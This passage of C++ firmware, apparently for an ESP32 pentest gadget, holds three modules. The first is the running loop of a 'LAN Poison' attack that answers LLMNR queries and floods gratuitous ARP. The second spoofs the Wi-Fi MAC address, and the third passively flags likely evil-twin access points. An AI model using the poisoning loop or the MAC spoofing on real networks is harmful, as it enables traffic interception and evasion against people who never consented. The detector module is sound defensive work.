        udp.beginMulticast(IPAddress(224, 0, 0, 252), 5355);
        Fx::termLine(String("[+] joined ") + ourIp.toString(), C_GRN);
        Fx::termLine(String("[*] gw ") + gwIp.toString(), C_TXT);
        arpCount = 0; llmnrCount = 0; lastArp = 0; lastUi = 0;
        rframe = false; st = S_RUN;
      } else if (millis() - connStart > 12000) {
        Fx::termLine("[-] connect failed", C_RED);
        delay(700); WPick::need = true; st = S_SCAN;
      }
      if (isButtonPressedEdge(BTN_LEFT)) { WiFi.disconnect(true); WPick::need = true; st = S_SCAN; }
      if (featureExitButtonPressed()) feature_exit_requested = true;
      delay(20);
      break;
    case S_RUN:
      if (!rframe) {
        wifiFrame("LAN Poison active", ourIp.toString().c_str(), C_RED);
        Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
        rframe = true;
      }
      if (udp.parsePacket() > 0) handleLlmnr();
      if (millis() - lastArp > 1500) { sendGratArp(); lastArp = millis(); }
      if (millis() - lastUi > 500) {
        char l[44]; snprintf(l, sizeof(l), "ARP %lu  LLMNR %lu",
                             (unsigned long)arpCount, (unsigned long)llmnrCount);
        Fx::termLine(l, C_ORA); lastUi = millis();
      }
      if (isButtonPressedEdge(BTN_LEFT)) { udp.stop(); WiFi.disconnect(true); WPick::need = true; st = S_SCAN; }
      if (featureExitButtonPressed()) feature_exit_requested = true;
      delay(6);
      break;
  }
}
void exit() { udp.stop(); WiFi.disconnect(true); WiFi.mode(WIFI_OFF); }
}  // namespace FxLanPoison

// ─────────────────── MAC Random (privacy: spoof the WiFi MAC) ───────────────────
namespace FxMacRandom {
static uint8_t origMac[6];
static bool haveOrig = false, frame = false;
static void drawNow() {
  uint8_t m[6]; esp_wifi_get_mac(WIFI_IF_STA, m);
  wifiFrame("MAC Random", "privacy: spoof WiFi MAC", C_GRN);
  char l[40];
  snprintf(l, sizeof(l), "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
  Fx::termLine("current MAC:", C_GRY);
  Fx::termLine(l, C_GRN);
  Fx::termLine("R = random   D = restore", C_GRY);
  Fx::nav("Back", "Restore", "Exit", nullptr, "Random");
}
void setup() {
  feature_exit_requested = false; setTouchButtonInputEnabled(true);
  WiFi.mode(WIFI_STA); delay(50);
  if (!haveOrig) { esp_wifi_get_mac(WIFI_IF_STA, origMac); haveOrig = true; }
  frame = false;
}
void loop() {
  if (!frame) { drawNow(); frame = true; }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    uint8_t m[6]; for (int i = 0; i < 6; i++) m[i] = (uint8_t)random(256);
    m[0] = (m[0] & 0xFE) | 0x02;            // locally-administered, unicast
    WiFi.mode(WIFI_STA);
    esp_wifi_set_mac(WIFI_IF_STA, m);
    frame = false;
  }
  if (isButtonPressedEdge(BTN_DOWN) && haveOrig) {
    esp_wifi_set_mac(WIFI_IF_STA, origMac);
    frame = false;
  }
  if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
  delay(10);
}
void exit() {}
}  // namespace FxMacRandom

// ─────────────────── Pineapple Detect (evil-twin / karma heuristic) ───────────────────
// Passive scan: flags any SSID advertised by 2+ different BSSIDs (a classic evil-twin /
// WiFi-Pineapple karma indicator) and marks open duplicates. Note: mesh networks and
// range extenders also share an SSID across BSSIDs, so treat hits as a lead, not proof.
namespace FxPineapple {
static bool frame = false;
void setup() { feature_exit_requested = false; setTouchButtonInputEnabled(true); frame = false; }
static void scanAndShow() {
  wifiFrame("Pineapple Detect", "evil-twin / karma scan", C_RED);
  Fx::termLine("[*] scanning...", C_TXT);
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.mode(WIFI_OFF); delay(60);
  WiFi.mode(WIFI_STA); delay(250);
  int n = WiFi.scanNetworks(false, true);
  if (n <= 0) { delay(500); n = WiFi.scanNetworks(false, true); }
  int flagged = 0, total = (n < 0) ? 0 : n;
  for (int i = 0; i < n; i++) {
    String si = WiFi.SSID(i);
    if (si.length() == 0) continue;
    bool first = true;
    for (int j = 0; j < i; j++) if (WiFi.SSID(j) == si) { first = false; break; }
    if (!first) continue;
    int same = 0; bool openOne = false;
    for (int j = 0; j < n; j++)
      if (WiFi.SSID(j) == si) { same++; if (WiFi.encryptionType(j) == WIFI_AUTH_OPEN) openOne = true; }
    if (same >= 2) {
      char l[48]; snprintf(l, sizeof(l), "[!] %.16s x%d%s", si.c_str(), same, openOne ? " OPEN" : "");
      Fx::termLine(l, C_RED); flagged++;
    }
  }
  char s[40]; snprintf(s, sizeof(s), "%d APs, %d suspicious", total, flagged);
  Fx::termLine(s, flagged ? C_ORA : C_GRN);
  if (flagged == 0) Fx::termLine("[+] no evil-twin pattern", C_GRN);
  Fx::termLine("R = rescan", C_GRY);
  WiFi.scanDelete();
  Fx::nav("Back", nullptr, "Exit", nullptr, "Rescan");
}
void loop() {
  if (!frame) { scanAndShow(); frame = true; }
  if (isButtonPressedEdge(BTN_RIGHT)) frame = false;
  if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
  delay(10);
}
void exit() {}
}  // namespace FxPineapple
